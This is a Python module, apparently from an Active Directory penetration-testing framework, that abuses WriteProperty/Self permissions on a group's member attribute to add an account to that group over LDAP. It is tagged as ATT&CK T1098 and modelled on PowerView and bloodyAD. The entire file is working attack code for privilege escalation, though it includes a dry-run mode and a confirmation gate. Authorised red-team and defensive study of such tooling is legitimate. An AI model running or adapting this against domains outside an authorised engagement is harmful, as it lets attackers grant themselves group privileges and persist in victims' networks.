"""rpc.add-member — abuse WriteProperty/Self on a group's `member`
attribute to add a principal to a group (DESIGN.md §5.6 "ACL abuse").
Mirrors `net rpc group addmem` / PowerView's Add-DomainGroupMember /
bloodyAD's `add groupMember`.

STATE_CHANGING: writes the group's membership, so it goes through the
engine's confirmation gate like every other write action. Unlike
set_password, this does not require LDAPS — AD only blocks unicodePwd
writes over plaintext, not ordinary attribute modifies.
"""
from __future__ import annotations

from froot.core.module import Finding, Impact, Module, ModuleContext, ModuleResult, Phase
from froot.core.registry import default_registry
from froot.domains.ad.proto.ldap_client import LdapClient


class AddGroupMemberModule(Module):
    id = "rpc.add-member"
    phase = Phase.ACCESS
    attack_ids = ("T1098",)
    impact = Impact.STATE_CHANGING
    summary = "Add a principal to a group by abusing WriteProperty/Self on its member attribute"
    mirrors = "net rpc group addmem / PowerView Add-DomainGroupMember / bloodyAD add groupMember"
    requires = ("LDAP_REACHABLE", "VALID_CREDENTIAL")
    options = (
        (("--group",), {"required": True, "help": "group to add the member to (sAMAccountName or DN)"}),
        (("--member",), {"required": True, "help": "account to add as a member (sAMAccountName or DN)"}),
    )

    def help_text(self) -> str:
        # See SetPasswordModule.help_text() — same "rpc" display-name patch.
        return super().help_text().replace(f"froot {self.phase.value} ", "froot rpc ", 1)

    def _resolve(self, client: LdapClient, name: str) -> str:
        # Resolved live over LDAP on every call (LdapClient.resolve_dn) —
        # no dependency on the local graph db / a prior `enum` run. A "="
        # means the operator already passed a DN directly.
        return name if "=" in name else client.resolve_dn(name)

    def run(self, ctx: ModuleContext) -> ModuleResult:
        target = ctx.require_target()
        client = LdapClient(target, ctx.auth).connect()
        try:
            group_dn = self._resolve(client, ctx.params["group"])
            member_dn = self._resolve(client, ctx.params["member"])
            client.add_group_member(member_dn, group_dn)
        finally:
            client.close()

        return ModuleResult(
            findings=[
                Finding(
                    summary=f"added '{member_dn}' to group '{group_dn}'",
                    severity="high",
                    data={"member": member_dn, "group": group_dn},
                )
            ]
        )

    def dry_run(self, ctx: ModuleContext) -> ModuleResult:
        target = ctx.require_target()
        client = LdapClient(target, ctx.auth).connect()
        try:
            group_dn = self._resolve(client, ctx.params["group"])
            member_dn = self._resolve(client, ctx.params["member"])
        finally:
            client.close()
        return ModuleResult(
            findings=[
                Finding(summary=f"would add '{member_dn}' to group '{group_dn}' (no write performed)")
            ]
        )


default_registry.register(AddGroupMemberModule())
